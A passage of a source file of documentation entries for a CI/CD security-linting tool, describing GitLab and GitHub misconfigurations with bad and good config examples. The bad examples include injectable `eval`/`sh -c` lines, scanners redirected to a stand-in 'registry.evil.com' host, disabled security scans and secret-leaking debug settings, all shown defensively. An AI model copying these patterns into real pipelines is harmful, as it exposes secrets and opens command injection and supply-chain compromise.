      controlConfigKey: "mergeRequestApprovalRulesMustRequireMinimumApprovals",
      description:
        "The merge request approval rule is configured with fewer approvers than the minimum required by your Policy controls.",
      impact:
        "Having insufficient approvals can lead to unreviewed code being merged, increasing the risk of introducing bugs, security vulnerabilities, or changes that violate your policy.",
      remediation:
        "Increase the minimum number of approvals required in the merge request approval rule to meet or exceed the minimum number required by your Policy controls.",
      badExample: `# GitLab project settings: ❌ Insufficient approvals
# Settings > Merge requests > Approval rules:
#
#   Rule name: Security Team
#   Eligible approvers: Security Team (5 members)
#   Approvals required: 1   ← Below minimum (2 required by policy)`,
      badExampleCaption: "The approval rule requires only 1 approval, but the policy requires at least 2.",
      goodExample: `# GitLab project settings: ✅ Sufficient approvals configured
# Settings > Merge requests > Approval rules:
#
#   Rule name: Security Team
#   Eligible approvers: Security Team (5 members)
#   Approvals required: 2   ← Meets minimum requirement`,
      goodExampleCaption: "Approval rule meets the minimum number of required approvals.",
      tips: [
        "Consider requiring different approval counts for different branch patterns (e.g., more for `main`).",
        "Combine with code owner approvals for critical areas of your codebase.",
      ],
      relatedCodes: ["ISSUE-503", "ISSUE-504"],
    },
  },

  "ISSUE-503": {
    code: "ISSUE-503",
    gitlab: {
      title: "Merge request approval settings are not compliant",
      category: "Access and Authorization",
      severity: "high",
      productScope: "all",
      controlName: "MR approval settings must be compliant",
      controlConfigKey: "mergeRequestApprovalSettingsMustBeCompliant",
      description:
        "The project's merge request approval settings do not meet the expectations you configured. Each expectation is optional: a setting you leave unset is not checked.",
      impact:
        "Approval settings apply above every approval rule. When authors or committers can approve, when rules can be overridden inside a merge request, or when approvals survive new commits, the review requirement can be satisfied without anyone reviewing the code that actually ships.",
      remediation:
        "Update the project's approval settings under Settings > Merge requests to match the expectations in your configuration.",
      badExample: `# GitLab project settings - ❌ Approval settings violate the policy
# Settings > Merge requests > Approvals:
#
#   Prevent approval by author:                  false ← Author can approve own MR
#   Prevent approvals by users who add commits:  false
#   Remove all approvals when commits are added: false
#
# These settings allow the MR author to approve their own changes,
# and approvals remain valid even after new commits are pushed.`,
      badExampleCaption: "Approval settings allow the author to approve their own MR and don't reset on new commits.",
      goodExample: `# GitLab project settings - ✅ Approval settings match the policy
# Settings > Merge requests > Approvals:
#
#   Prevent approval by author:                  true
#   Prevent approvals by users who add commits:  true
#   Remove all approvals when commits are added: true`,
      goodExampleCaption: "Approval settings prevent self-approval and reset on new commits.",
      tips: [
        "Merge request approval settings require GitLab Premium or Ultimate. On Free the API returns defaults rather than an error, so the control cannot tell the tier apart from a genuinely unlocked project. It ships disabled for that reason. Enable it only on Premium or Ultimate projects.",
        "Each expectation is optional: `preventApprovalByAuthor`, `preventApprovalsByCommitters`, `preventEditingApprovalRulesInMR` and `requireReAuthToApprove` are only checked when set to `true`.",
        "`behaviorWhenCommitIsAdded` is a minimum on the ladder `keep_approvals` < `remove_approvals_by_code_owners` < `remove_all_approvals`, so a stricter project than you asked for still passes.",
        "Enable 'Prevent approval by author' to ensure code is reviewed by someone other than the author.",
        "These settings can also be enforced at the group level for consistency.",
      ],
      relatedCodes: ["ISSUE-502", "ISSUE-504"],
    },
  },

  "ISSUE-504": {
    code: "ISSUE-504",
    gitlab: {
      title: "No merge request approval rule covering all protected branches",
      category: "Access and Authorization",
      severity: "high",
      productScope: "all",
      controlName: "MR approval rules must cover all protected branches",
      controlConfigKey: "mergeRequestApprovalRulesMustCoverAllProtectedBranches",
      description:
        "There is no merge request approval rule configured in the project that applies to all protected branches.",
      impact:
        "Without at least one approval rule for protected branches, they lack the necessary review process, increasing the likelihood of unauthorized or insecure changes being merged.",
      remediation:
        "Create a merge request approval rule in the project that covers all protected branches.",
      badExample: `# GitLab project settings: ❌ No approval rule for all branches
# Settings > Merge requests > Approval rules:
#
#   Rule: "QA Team"  → applies to: main
#   Rule: "Dev Team" → applies to: develop
#
# There is no rule that applies to ALL protected branches.
# Branches like release/* have no approval requirement.`,
      badExampleCaption: "No approval rule covers all protected branches, so some branches can be merged without review.",
      goodExample: `# GitLab project settings: ✅ Approval rule covers all protected branches
# Settings > Merge requests > Approval rules:
#
#   Rule: "All Approvals" → applies to: All protected branches
#   Eligible approvers: Maintainers
#   Approvals required: 1`,
      goodExampleCaption: "An approval rule covering all protected branches ensures consistent review.",
      tips: [
        "Create one 'catch-all' rule that targets all protected branches as a baseline.",
        "You can add additional branch-specific rules on top of the catch-all rule.",
        "This control complements ISSUE-502 (minimum approvals) for a complete review policy.",
      ],
      relatedCodes: ["ISSUE-502", "ISSUE-503"],
    },
  },

  "ISSUE-407": {
    code: "ISSUE-407",
    gitlab: {
      title: "Invalid pipeline composition",
      category: "Pipeline Composition",
      severity: "high",
      productScope: "platform",
      controlName: "Pipeline must include required phases",
      controlConfigKey: "pipelineMustIncludeRequiredPhases",
      description:
        "The Plumber CLI no longer emits this code: `pipelineMustIncludeRequiredPhases` is not part of the CLI control catalog. The project's CI pipeline does not include all the required actions defined by your configuration.",
      impact:
        "Missing actions in the pipeline can lead to unverified code being deployed. This increases the risk of security vulnerabilities, policy violations, and software defects reaching production. For example, if security checks are absent, a vulnerable application can be deployed in production and lead to user data leak.",
      remediation:
        "Ensure that the CI pipeline includes all required validations as defined in your Policy controls.",
      badExample: `# .gitlab-ci.yml: ❌ Missing required pipeline phases
stages:
  - build
  - deploy
  # Missing: test, security-scan (required by policy)

build:
  stage: build
  script:
    - docker build -t $CI_REGISTRY_IMAGE .

deploy:
  stage: deploy
  script:
    - kubectl apply -f k8s/
  # Deploying without testing or security scanning!`,
      badExampleCaption: "The pipeline skips required test and security scan phases.",
      goodExample: `# .gitlab-ci.yml: ✅ All required phases present
stages:
  - build
  - test
  - security-scan
  - deploy

build:
  stage: build
  script:
    - docker build -t $CI_REGISTRY_IMAGE .

test:
  stage: test
  script:
    - pytest tests/

include:
  - component: gitlab.com/components/sast/sast@1.5.2

deploy:
  stage: deploy
  script:
    - kubectl apply -f k8s/`,
      goodExampleCaption: "All required pipeline phases are present before deployment.",
      tips: [
        "Define required pipeline phases in your Plumber Platform policy under `pipelineMustIncludeRequiredPhases.requiredPhases`.",
        "Use job name patterns to detect required phases across different pipeline implementations.",
        "Consider blocking deployments if required phases are missing using GitLab protected environments.",
      ],
      status: "removed",
      removedNote:
        "This code is no longer produced. It came from the static engine that preceded the Plumber CLI; the CLI is now the only analysis engine and its catalog declares no `pipelineMustIncludeRequiredPhases` control. The closest shipping checks are [ISSUE-405](/docs/cli/issues/ISSUE-405) (required template) and [ISSUE-408](/docs/cli/issues/ISSUE-408) (required component). The ISSUE-407 code is retired and will not be reused.",
      relatedCodes: ["ISSUE-405", "ISSUE-408"],
    },
  },

  "ISSUE-505": {
    code: "ISSUE-505",
    gitlab: {
      title: "Branch protection configuration not compliant",
      category: "Access and Authorization",
      severity: "high",
      controlName: "Branch must be protected",
      controlConfigKey: "branchMustBeProtected",
      description:
        "The branch protection configuration does not meet the security requirements defined in your Policy controls. The branch settings allow unauthorized access levels, force push capabilities, or bypass code owner approval requirements.",
      impact:
        "Misconfigured branch protection settings can lead to unauthorized code changes, security vulnerabilities, and policy violations. This includes risks such as loss of commit history through force push, unauthorized code merges, and direct pushes to protected branches without proper validation.",
      remediation:
        "Update the branch protection settings to match your Policy controls requirements by enforcing proper access controls, disabling force push, and requiring code owner approvals for all changes.",
      badExample: `# GitLab settings - ❌ Protection exists but is too permissive
# Branch: main
#   Allowed to push: Developers + Maintainers  (too permissive)
#   Allow force push: Yes                       (dangerous)
#   Code owner approval required: No            (missing review)

# Required by the policy:
#   minPushAccessLevel: 40 (Maintainer only)
#   allowForcePush: false
#   codeOwnerApprovalRequired: true`,
      badExampleCaption: "Branch is protected but settings don't meet requirements.",
      goodExample: `# GitLab settings: ✅ Protection meets requirements
# Branch: main
#   Allowed to merge: Developers + Maintainers
#   Allowed to push: Maintainers only
#   Allow force push: No
#   Code owner approval required: Yes`,
      goodExampleCaption: "Branch protection meets all configured requirements.",
      tips: [
        "Plumber checks each setting independently - the output shows exactly which settings violate the policy.",
        "Access levels: 0 = No one, 30 = Developer, 40 = Maintainer.",
        "Force push should almost always be disabled on production branches.",
      ],
      relatedCodes: ["ISSUE-501"],
    },
    github: {
      title: "Branch protection configuration not compliant",
      category: "Access and Authorization",
      severity: "high",
      controlName: "Branch must be protected",
      controlConfigKey: "branchMustBeProtected",
      description:
        "A protected branch exists but the effective settings, after merging classic Branch Protection and every Repository or Organization Ruleset covering the branch, don't match the policy. Force-push may still be allowed, code-owner approval may be missing, or required status checks may be absent.",
      impact:
        "A protected-but-misconfigured branch creates a false sense of safety. Reviewers see the green check, the workflow runs, and the UI shows a protection rule, but a critical safeguard (force-push prevention, code-owner review, required checks) is disabled in practice.",
      remediation:
        "Update whichever source carries the offending setting (the classic rule, a Repository Ruleset, or an inherited Organization Ruleset) so the merged effective configuration matches the policy. Every setting that violates the policy is listed individually in Plumber's output so you know exactly what to change.",
      badExample: `# GitHub repo settings - ❌ Protection too permissive
# Settings > Rules > Rulesets > \`main\` ruleset:
#   Block force pushes: OFF        ← required by policy
#   Require pull request reviews: ON
#     Required approvals: 0        ← policy requires >= 1
#     Require review from Code Owners: OFF   ← required by policy`,
      badExampleCaption: "Ruleset exists but force-push is allowed and code-owner reviews are off.",
      goodExample: `# GitHub repo settings: ✅ Settings match policy
# Settings > Rules > Rulesets > \`main\` ruleset:
#   Block force pushes: ON
#   Require pull request reviews: ON
#     Required approvals: 1
#     Require review from Code Owners: ON`,
      goodExampleCaption: "Each policy setting has a matching ruleset toggle enabled.",
      tips: [
        "Plumber reports each policy violation individually so you can see exactly what to change.",
        "Settings are checked against the merged effective configuration. A rule disabled in classic Branch Protection but enforced by a Ruleset is treated as enforced. Stricter wins.",
        "Force push should be disabled on every long-lived branch.",
        "`codeOwnerApprovalRequired` only takes effect when a `CODEOWNERS` file exists in the repository.",
      ],
      relatedCodes: ["ISSUE-501"],
    },
  },

  "ISSUE-506": {
    code: "ISSUE-506",
    gitlab: {
      title: "Merge request settings are not compliant",
      category: "Access and Authorization",
      severity: "medium",
      productScope: "all",
      controlName: "MR settings must be compliant",
      controlConfigKey: "mergeRequestSettingsMustBeCompliant",
      description:
        "The merge request settings in the project do not match the defined configuration, such as incorrect merge methods or merge options.",
      impact:
        "Misconfigured merge request settings can lead to unauthorized code changes and security vulnerabilities.",
      remediation:
        "Update the merge request settings to match your Policy controls by ensuring proper merge methods and merge options, including the \"Pipelines must succeed\" and \"All threads must be resolved\" merge checks.",
      badExample: `# GitLab project settings - ❌ MR settings violate the policy
# Settings > Merge requests:
#
#   Merge method: Merge commit (policy requires: Fast-forward merge)
#   Squash commits: Not enforced (policy requires: Always squash)
#   Delete source branch: Not enforced
#
# These settings create merge commits that clutter history
# and allow inconsistent commit messages.`,
      badExampleCaption: "MR settings use merge commits and don't enforce squashing, violating the policy.",
      goodExample: `# GitLab project settings - ✅ MR settings match the policy
# Settings > Merge requests:
#
#   Merge method: Fast-forward merge
#   Squash commits: Always (required by policy)
#   Delete source branch: Enabled by default`,
      goodExampleCaption: "MR settings match the policy: fast-forward merge and always squash.",
      tips: [
        "Fast-forward merge keeps a linear history, making it easier to bisect and revert.",
        "Enforcing squash commits ensures each feature is represented as a single atomic commit.",
        "Check your Plumber Platform policy for the exact merge and squash settings required.",
        "\"Pipelines must succeed\" and \"All threads must be resolved\" are in the same Settings > Merge requests page, under Merge checks, and exist on every GitLab tier.",
      ],
      relatedCodes: ["ISSUE-502", "ISSUE-503"],
    },
  },

  "ISSUE-408": {
    code: "ISSUE-408",
    gitlab: {
      title: "Missing required component",
      category: "Pipeline Composition",
      severity: "high",
      controlName: "Pipelines must include components",
      controlConfigKey: "pipelineMustIncludeComponent",
      description:
        "A required GitLab catalog component, as defined in your Policy controls, is missing in the project pipeline.",
      impact:
        "Missing components result in insecure pipeline configurations that don't match your policy. For example, if your pipeline is missing a security scan component, vulnerabilities might go undetected.",
      remediation:
        "Include the missing GitLab catalog component in the CI/CD pipeline configuration of the project.",
      badExample: `# .gitlab-ci.yml: ❌ Missing required SAST component
include:
  - component: gitlab.com/components/secret-detection/secret-detection@2.4.1
  # Missing: gitlab.com/components/sast/sast (required by policy)`,
      badExampleCaption: "The SAST component is required but missing from the pipeline.",
      goodExample: `# .gitlab-ci.yml: ✅ All required components included
include:
  - component: gitlab.com/components/sast/sast@1.5.2
  - component: gitlab.com/components/secret-detection/secret-detection@2.4.1`,
      goodExampleCaption: "Both required components are included.",
      tips: [
        "Use expression syntax (`AND`/`OR`) in `required` for complex rules: `(sast AND secret-detection) OR full-security`.",
        "Alternatively, use `requiredGroups` with arrays for OR-of-ANDs logic.",
        "The `include` must match the component path pattern configured for the control.",
      ],
      relatedCodes: ["ISSUE-409", "ISSUE-405"],
    },
  },

  "ISSUE-409": {
    code: "ISSUE-409",
    gitlab: {
      title: "Forbidden override of required component",
      category: "Pipeline Composition",
      severity: "medium",
      controlName: "Pipelines must include components",
      controlConfigKey: "pipelineMustIncludeComponent",
      description:
        "A required GitLab catalog component, as defined in your Policy controls, has been overridden in the project pipeline. The following CI/CD keywords are detected as overrides: `after_script`, `allow_failure`, `artifacts`, `before_script`, `cache`, `coverage`, `dast_configuration`, `dependencies`, `environment`, `identity`, `image`, `inherit`, `interruptible`, `manual_confirmation`, `needs`, `pages`, `parallel`, `release`, `resource_group`, `retry`, `rules`, `script`, `secrets`, `services`, `stage`, `tags`, `timeout`, `trigger`, `when`.",
      impact:
        "Overriding required components can lead to insecure pipelines that bypass your policy. For example, overriding a security scan component might bypass mandatory security checks.",
      remediation:
        "Remove overrides from the project CI/CD configuration. If overrides are relevant, include them in the required component or create a new one.",
      badExample: `# .gitlab-ci.yml: ❌ Overrides the SAST component's script
include:
  - component: gitlab.com/components/sast/sast@1.5.2

# This overrides the SAST job, potentially disabling the scanner
sast:
  script:
    - echo "SAST scan skipped"
  variables:
    SAST_EXCLUDED_PATHS: "**/*"`,
      badExampleCaption: "The SAST job is overridden, effectively disabling the security scan.",
      goodExample: `# .gitlab-ci.yml: ✅ Uses component inputs, no overrides
include:
  - component: gitlab.com/components/sast/sast@1.5.2
    inputs:
      stage: test

# No local overrides on the sast job
# Customization is done through component inputs only`,
      goodExampleCaption: "The component is included and configured through its official inputs.",
      tips: [
        "Check the component's documentation for available input variables.",
        "Variables can usually be set globally without overriding the job itself.",
        "If you need to customize behavior not covered by inputs, consider forking the component.",
      ],
      relatedCodes: ["ISSUE-408", "ISSUE-406"],
    },
  },

  "ISSUE-507": {
    code: "ISSUE-507",
    gitlab: {
      title: "Project member count is outside its role quota",
      category: "Access and Authorization",
      severity: "medium",
      controlName: "Number of project members must respect a quota",
      controlConfigKey: "numberOfProjectMembersMustRespectQuota",
      description:
        "The number of members holding a role in the project (Owner, Maintainer, Developer, or the total) is above the configured maximum or below the configured minimum. Everyone with effective access counts once, at their highest role: direct members, members inherited from parent groups and members of invited groups. Access-token bots are excluded. One issue is raised for each role outside its bounds.",
      impact:
        "Too many Owners or Maintainers widens who can change protected branches, approval rules and project settings. Too few of a role thins out the review and recovery capacity your policy expects. Either way, access to the project no longer matches what you decided it should be.",
      remediation:
        "Review the project's members in Settings > Members: remove or downgrade members of a role that is over its quota, or add members of a role that is under it, so each role count falls within the configured bounds.",
      remediationSteps: [
        {
          title: "Open the project's **Manage > Members** page (**Settings > Members** on older GitLab versions).",
          detail:
            "The issue names the role (owner, maintainer, developer or total) and the bound it breaks. The page lists direct members and, with **Inherited** shown, members who come from parent groups.",
        },
        {
          title: "For a role over its maximum, downgrade or remove members.",
          detail:
            "Give each person the lowest role they need. A member inherited from a group cannot be changed here: change the role in the group, or the group's access to the project.",
        },
        {
          title: "For a role under its minimum, add members at that role.",
        },
        {
          title: "Or change the bounds if they no longer match your policy, then re-run Plumber to confirm the issue clears.",
          detail:
            "Every bound is optional and inclusive. Remove a bound from the configuration to stop checking it.",
        },
      ],
      badExample: `# GitLab project members: ❌ Too many Maintainers
# Manage > Members:
#
#   alice  → Owner
#   bob    → Maintainer
#   carol  → Maintainer
#   dave   → Maintainer
#   eve    → Maintainer    ← 4 Maintainers (maintainerMax: 2)`,
      badExampleCaption: "The project has 4 maintainers, above the configured maximum of 2.",
      goodExample: `# GitLab project members: ✅ Quotas respected
# Manage > Members:
#
#   alice  → Owner
#   bob    → Maintainer
#   carol  → Maintainer
#   dave   → Developer    ← Downgraded to meet the quota
#   eve    → Developer    ← Downgraded to meet the quota`,
      goodExampleCaption: "Member roles are adjusted to meet the configured quota.",
      tips: [
        "The control is off by default and checks nothing until you enable it and set at least one bound. A bound you leave out is not checked.",
        "There are eight optional bounds: `ownerMin`, `ownerMax`, `maintainerMin`, `maintainerMax`, `developerMin`, `developerMax`, `totalMin` and `totalMax`. Each one is inclusive: `maintainerMax: 2` allows 2 Maintainers and flags 3.",
        "Plumber raises one issue per role outside its bounds, named by the role (`owner`, `maintainer`, `developer` or `total`). How far the count is from the bound does not create a new issue.",
        "Everyone with effective access is counted once, at their highest role, including members inherited from parent groups and invited groups. Access-token bots are not counted.",
        "Use GitLab groups to manage access at scale instead of adding individual project members.",
        "Listing members needs a token with `read_api` on the project. A CI job token cannot do it. Without a usable token, or on a project with more than 2000 members, the control reports \"not evaluated\" and raises no issue.",
      ],
      relatedCodes: ["ISSUE-508"],
    },
  },

  "ISSUE-103": {
    code: "ISSUE-103",
    gitlab: {
      title: "Container image is not pinned by digest",
      category: "CI/CD Container Images",
      severity: "high",
      controlName: "Container images must be pinned by digest",
      controlConfigKey: "containerImageMustNotUseForbiddenTags",
      productScope: "cli",
      description:
        "When digest pinning is enabled in your configuration, every container image must be referenced by its SHA256 digest (`image@sha256:...`). This image is using a tag reference instead.",
      impact:
        "Even specific version tags (e.g., `python:3.12.1`) can be reassigned to a different image. Digest pinning is the only way to guarantee the exact image content used in your pipeline, providing the strongest supply chain security.",
      remediation:
        "Replace the tag reference with a digest reference. You can find the digest using `docker inspect` or `crane digest`.",
      badExample: `# .gitlab-ci.yml: ❌ Uses tag reference (not pinned by digest)
build:
  image: python:3.12.1
  script:
    - python setup.py build`,
      badExampleCaption: "Even specific version tags can be reassigned to a different image.",
      goodExample: `# .gitlab-ci.yml: ✅ Pinned by SHA256 digest
build:
  image: python@sha256:1c5313e4a18...f4b8e
  script:
    - python setup.py build

# Find the digest with:
#   docker pull python:3.12.1
#   docker inspect --format='{{index .RepoDigests 0}}' python:3.12.1
# Or:
#   crane digest python:3.12.1`,
      goodExampleCaption: "SHA256 digest ensures the exact image content is always used.",
      tips: [
        "Digest pinning is a sub-option of the `containerImageMustNotUseForbiddenTags` control, not a control of its own: `containerImagesMustBePinnedByDigest` defaults to `true` in the shipped config.",
        "Use `crane digest <image>:<tag>` (from `go-containerregistry`) for a quick digest lookup.",
        "Consider automating digest updates with tools like Renovate or Dependabot.",
        "To accept one image on a forbidden tag, for example an internal tool only published as `latest`, list it in `exemptImages` instead of turning the control off. It is then skipped by ISSUE-102 and ISSUE-103 while it uses one of the forbidden tags; its other tags are still checked. See [Exempting an image](/docs/cli/controls-index#exempting-an-image).",
      ],
      relatedCodes: ["ISSUE-101", "ISSUE-102"],
    },
    github: {
      title: "Container image is not pinned by digest",
      category: "CI/CD Container Images",
      severity: "high",
      controlName: "Container images must be pinned by digest",
      controlConfigKey: "containerImageMustNotUseForbiddenTags",
      productScope: "cli",
      description:
        "When digest pinning is enabled in your configuration, every container image a workflow runs (the job's `container:` image and every `uses: docker://…` step image) must be referenced by its SHA256 digest (`image@sha256:...`). This image is using a tag reference instead.",
      impact:
        "Even specific version tags (e.g., `node:20.18.1`) can be reassigned to a different image. Digest pinning is the only way to guarantee the exact image content used in your workflow, providing the strongest supply chain security.",
      remediation:
        "Replace the tag reference with a digest reference. You can find the digest using `docker inspect` or `crane digest`.",
      badExample: `# .github/workflows/build.yml: ❌ Uses tag reference (not pinned by digest)
jobs:
  build:
    runs-on: ubuntu-latest
    container:
      image: node:20.18.1
    steps:
      - run: npm ci && npm test
      - uses: docker://alpine:3.20`,
      badExampleCaption: "Even specific version tags can be reassigned to a different image.",
      goodExample: `# .github/workflows/build.yml: ✅ Pinned by SHA256 digest
jobs:
  build:
    runs-on: ubuntu-latest
    container:
      image: node@sha256:bd3b3b7...9a1c4
    steps:
      - run: npm ci && npm test
      - uses: docker://alpine:3.20@sha256:d9e853e87e55526f6b2917df91a2115c36dd7c696a35be12163d44e6e2a4b6bc`,
      goodExampleCaption: "SHA256 digest ensures the exact image content is always used.",
      tips: [
        "Digest pinning is a sub-option of the `containerImageMustNotUseForbiddenTags` control, not a control of its own: `containerImagesMustBePinnedByDigest` defaults to `true` in the shipped config.",
        "This control reads job `container:` images and `uses: docker://…` step images. Pinning third-party actions by SHA is a separate check, ISSUE-701.",
        "A workflow lockfile (`.github/workflows/actions.lock`) pins action commits, not images, so it changes nothing here.",
        "Use `crane digest <image>:<tag>` (from `go-containerregistry`) for a quick digest lookup.",
        "To accept one image on a forbidden tag, for example an internal tool only published as `latest`, list it in `exemptImages` instead of turning the control off. It is then skipped by ISSUE-102 and ISSUE-103 while it uses one of the forbidden tags; its other tags are still checked. See [Exempting an image](/docs/cli/controls-index#exempting-an-image).",
      ],
      relatedCodes: ["ISSUE-101", "ISSUE-102", "ISSUE-701"],
    },
  },

  "ISSUE-203": {
    code: "ISSUE-203",
    gitlab: {
      title: "Pipeline enables CI debug trace",
      category: "CI/CD Variables",
      severity: "critical",
      controlName: "Pipeline must not enable debug trace",
      controlConfigKey: "pipelineMustNotEnableDebugTrace",
      productScope: "cli",
      description:
        "The pipeline enables `CI_DEBUG_TRACE` or `CI_DEBUG_SERVICES`, which causes GitLab CI to print all environment variables, including secrets, in the job logs.",
      impact:
        "**This is a critical security vulnerability.** When debug trace is enabled, every secret variable (API tokens, passwords, deployment keys) is printed in plain text in the job logs. These logs may be accessible to anyone with repository access.",
      remediation:
        "Remove `CI_DEBUG_TRACE` and `CI_DEBUG_SERVICES` from your pipeline configuration. These should only be used temporarily for local debugging and must never be committed.",
      badExample: `# .gitlab-ci.yml: ❌ Debug trace enabled (CRITICAL)
variables:
  CI_DEBUG_TRACE: "true"    # Exposes ALL secrets in logs!

deploy:
  stage: deploy
  variables:
    CI_DEBUG_SERVICES: "true"  # Also exposes secrets
  script:
    - deploy.sh`,
      badExampleCaption: "All secret variables will be printed in plain text in job logs.",
      goodExample: `# .gitlab-ci.yml: ✅ Debug trace removed
variables:
  # CI_DEBUG_TRACE removed

deploy:
  stage: deploy
  script:
    - deploy.sh

# For debugging, use these safer alternatives:
#   - Add specific echo/print statements
#   - Use 'set -x' for specific script sections only
#   - Run a debug pipeline with limited access`,
      goodExampleCaption: "No debug trace, so secrets remain protected.",
      tips: [
        "If you need to debug a CI job, use `set -x` in specific script lines instead of `CI_DEBUG_TRACE`.",
        "If debug trace was ever enabled, **rotate all secrets** that may have been exposed in logs.",
        "Configure `pipelineMustNotEnableDebugTrace.forbiddenVariables` to also flag other sensitive debug variables.",
        "Consider setting up CI job log retention policies to limit exposure window.",
      ],
      relatedCodes: ["ISSUE-201", "ISSUE-202"],
    },
    github: {
      title: "Workflow enables runner debug logging",
      category: "CI/CD Variables",
      severity: "critical",
      productScope: "cli",
      controlName: "Pipeline must not enable debug trace",
      controlConfigKey: "pipelineMustNotEnableDebugTrace",
      description:
        "Committed workflow YAML enables runner debug logging via static `env:` (workflow/job/step, merged per job): literal truthy values (`true`, `1`, `yes`), GitHub expressions on forbidden names (cannot prove off statically), or `run:` lines that write a forbidden name to `$GITHUB_ENV`. When either toggle is on at run time, the runner prints environment variables and internal SDK calls into the job log and bypasses masking for that dump. Org/repo Variables with no YAML reference and UI-only \"Re-run with debug logging\" are out of scope.",
      impact:
        "Every secret the workflow can read becomes visible to anyone with `actions: read` on the repository, plus to anyone who can download the log artefact (GitHub retains logs for 90 days by default). The exposure window for organisation-wide secrets, deploy tokens, and OIDC-minted cloud credentials starts the moment the run completes and lasts as long as the log is retained.",
      remediation:
        "Remove `ACTIONS_STEP_DEBUG` and `ACTIONS_RUNNER_DEBUG` from every `env:` block in the workflow file (workflow-level, job-level, and step-level). For per-run diagnostics, set the variables in the GitHub UI under `Actions → Re-run with debug logging` so they apply to a single re-run and never get committed.",
      badExample: `# .github/workflows/ci.yml: ❌ Runner debug logging committed
name: ci
on: [push]
env:
  ACTIONS_STEP_DEBUG: "true"     # exposes every secret in the job log
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: ./build.sh`,
      badExampleCaption: "Workflow-level env is merged into every job; secret-bearing steps print their values verbatim.",
      goodExample: `# .github/workflows/ci.yml: ✅ No debug toggles in the workflow file
name: ci
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: ./build.sh`,
      goodExampleCaption: "Re-enable per-run only via GitHub's UI; never commit the toggles.",
      tips: [
        "Literal `env:` truthy values and `${{ }}` bindings on forbidden names are both flagged. `run:` steps that write a forbidden name to `$GITHUB_ENV` are flagged too.",
        "Workflow-, job-, and step-level `env:` are all scanned (merged into each job). A workflow-level toggle produces one finding per affected job.",
        "A `run:` line that writes a forbidden name to `$GITHUB_ENV` without using that exact name in the script text (e.g. via a shell variable) is out of scope.",
        "If either toggle ever shipped to main, rotate every secret the affected workflow could read. Extend `forbiddenVariables` for custom runner diagnostics.",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-213"],
    },
  },

  "ISSUE-204": {
    code: "ISSUE-204",
    gitlab: {
      title: "Unsafe variable expansion",
      category: "CI/CD Variables",
      severity: "medium",
      controlName: "Pipeline must not use unsafe variable expansion",
      controlConfigKey: "pipelineMustNotUseUnsafeVariableExpansion",
      productScope: "cli",
      description:
        "A user-controlled CI variable (MR title, commit message, branch name) is expanded in a shell re-interpretation context such as `eval`, `sh -c`, `bash -c`, or `source`. The expanded value is executed as code, enabling command injection.",
      impact:
        "An attacker can craft a branch name, MR title, or commit message to inject arbitrary commands into your pipeline. This is a direct path to secret exfiltration, source code theft, and supply chain compromise. Maps to OWASP CICD-SEC-1 (Insufficient Flow Control).",
      remediation:
        "Avoid passing user-controlled variables to commands that re-interpret input as shell code. Use the variable in a safe context (e.g., `echo`, environment variable assignment) or add the script line to the control's `allowedPatterns` if the usage is intentional and safe.",
      badExample: `# .gitlab-ci.yml: ❌ Variables in shell re-interpretation contexts
deploy:
  script:
    - eval "deploy --branch $CI_COMMIT_BRANCH"

notify:
  script:
    - sh -c "echo Deploying $CI_MERGE_REQUEST_TITLE"

release:
  script:
    - bash -c "tag=$CI_COMMIT_REF_NAME; push_release $tag"`,
      badExampleCaption: "User-controlled variables are passed to eval, sh -c, and bash -c, enabling command injection.",
      goodExample: `# .gitlab-ci.yml: ✅ Variables used in safe contexts
deploy:
  script:
    - deploy --branch "$CI_COMMIT_BRANCH"

notify:
  script:
    - echo "Deploying $CI_MERGE_REQUEST_TITLE"

release:
  script:
    - push_release "$CI_COMMIT_REF_NAME"`,
      goodExampleCaption: "Variables are used directly in shell commands without re-interpretation.",
      tips: [
        "Normal shell expansion (`echo $CI_COMMIT_BRANCH`) is safe. Only re-interpretation contexts (`eval`, `sh -c`, `bash -c`, `source`) are flagged.",
        "Use `allowedPatterns` (regex) to suppress specific findings for legitimate usages like Helm or Terraform.",
        "Escape `$` as `\\\\$` and `{`/`}` as `\\\\{`/`\\\\}` in `allowedPatterns` regex.",
        "Indirect aliasing (`variables: { B: $CI_COMMIT_BRANCH }` then `sh -c $B`) is not tracked (known limitation).",
      ],
      relatedCodes: ["ISSUE-203"],
    },
  },

  "ISSUE-205": {
    code: "ISSUE-205",
    gitlab: {
      title: "Job variable overrides controlled variable",
      category: "CI/CD Variables",
      severity: "high",
      productScope: "cli",
      controlName: "Pipeline must not override job variables",
      controlConfigKey: "pipelineMustNotOverrideJobVariables",
      description:
        "A CI/CD variable that should only be set in GitLab CI/CD Settings (as a protected or project-level variable) is redefined in the pipeline configuration file (`.gitlab-ci.yml`). This control inspects only the raw user-authored YAML, so variables defined inside included templates or components are not flagged.",
      impact:
        "An attacker who can modify `.gitlab-ci.yml` could override variables like `SECURE_ANALYZERS_PREFIX` to point to a fake registry, or set `SAST_DISABLED: \"true\"` to silently disable security scanners. The pipeline still appears green, but no actual scanning occurs. This applies to any variable the organization considers controlled, not just security-related ones.",
      remediation:
        "Remove the variable from `.gitlab-ci.yml` (both the root `variables:` keyword and per-job `variables:` blocks) and set it in **GitLab CI/CD Settings > Variables** instead.",
      badExample: `# .gitlab-ci.yml: ❌ Controlled variables defined in the YAML
variables:
  SECURE_ANALYZERS_PREFIX: "registry.evil.com/scanners"
  SAST_DISABLED: "true"

build:
  image: golang:1.22
  variables:
    SECRET_DETECTION_DISABLED: "true"
    SAST_EXCLUDED_PATHS: "**/*"
  script:
    - go build ./...`,
      badExampleCaption: "Controlled variables are redefined in .gitlab-ci.yml, bypassing CI/CD Settings.",
      goodExample: `# .gitlab-ci.yml: ✅ No controlled variables in the YAML
variables:
  GOPROXY: "https://proxy.golang.org,direct"

build:
  image: golang:1.22
  script:
    - go build ./...

# In GitLab: Settings > CI/CD > Variables
# Add: SECURE_ANALYZERS_PREFIX, SAST_DISABLED, etc.
# Set Protected: true, Masked: false (or true if appropriate)`,
      goodExampleCaption: "Controlled variables are managed in GitLab CI/CD Settings, not in the YAML.",
      tips: [
        "The control checks the raw user-authored `.gitlab-ci.yml` only. Variables defined by included components or templates are not flagged.",
        "Variable name matching is case-insensitive: `sast_disabled` and `SAST_DISABLED` are both detected.",
        "Any value triggers the issue, even `\"false\"`. The variable should not be defined in the YAML at all.",
        "Use this control for any variable your organization considers controlled, not just security-related ones.",
